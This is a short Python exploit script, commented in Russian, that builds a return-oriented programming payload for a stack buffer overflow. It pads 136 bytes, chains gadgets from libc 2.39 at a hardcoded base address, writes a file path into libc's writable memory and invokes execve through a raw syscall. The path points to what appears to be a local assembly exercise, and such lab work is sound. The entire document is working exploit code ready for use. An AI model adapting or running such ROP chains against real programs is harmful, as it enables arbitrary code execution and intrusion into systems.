#!/usr/bin/env python3
import sys
from struct import pack

p = lambda x : pack('<Q', x)

BASE = 0x7ffff7da3000
g = lambda off : p(BASE + off)

# Гаджеты из libc 2.39 (Ubuntu 24.04) — БЕД leave!
POP_RAX  = 0xdd337    # pop rax; ret
POP_RDI  = 0x10c08d   # pop rdi; ret
POP_RSI  = 0x110b7d   # pop rsi; ret
MOV_RDI  = 0x45c63    # mov [rdi], rax; xor eax, eax; ret
XOR_RDX  = 0xb5eb0    # xor edx, edx; mov eax, edx; ret
SYSCALL  = 0x99096    # syscall; ret

# Writable-секция libc (rw-p): 0x7ffff7fa7000 = BASE + 0x204000
W = 0x204000

rop  = b'A' * 136   # 128 буфер + 8 saved RBP (из IDA: sub rsp, 0x80)

# --- Пишем путь "/workspaces/asm/l5/sc.py" (24 байта) в writable-секцию ---
rop += g(POP_RAX) + b'/workspa'
rop += g(POP_RDI) + p(BASE + W + 0x00)
rop += g(MOV_RDI)

rop += g(POP_RAX) + b'ces/asm/'
rop += g(POP_RDI) + p(BASE + W + 0x08)
rop += g(MOV_RDI)

rop += g(POP_RAX) + b'l5/sc.py'
rop += g(POP_RDI) + p(BASE + W + 0x10)
rop += g(MOV_RDI)

# --- Аргументы execve ---
rop += g(POP_RDI) + p(BASE + W)          # rdi = указатель на путь
rop += g(POP_RSI) + p(0)                 # rsi = NULL (argv)
rop += g(XOR_RDX)                        # rdx = 0 (envp), rax = 0
rop += g(POP_RAX) + p(59)                # rax = 59 (sys_execve)

# --- Вызов ---
rop += g(SYSCALL)

sys.stdout.buffer.write(rop)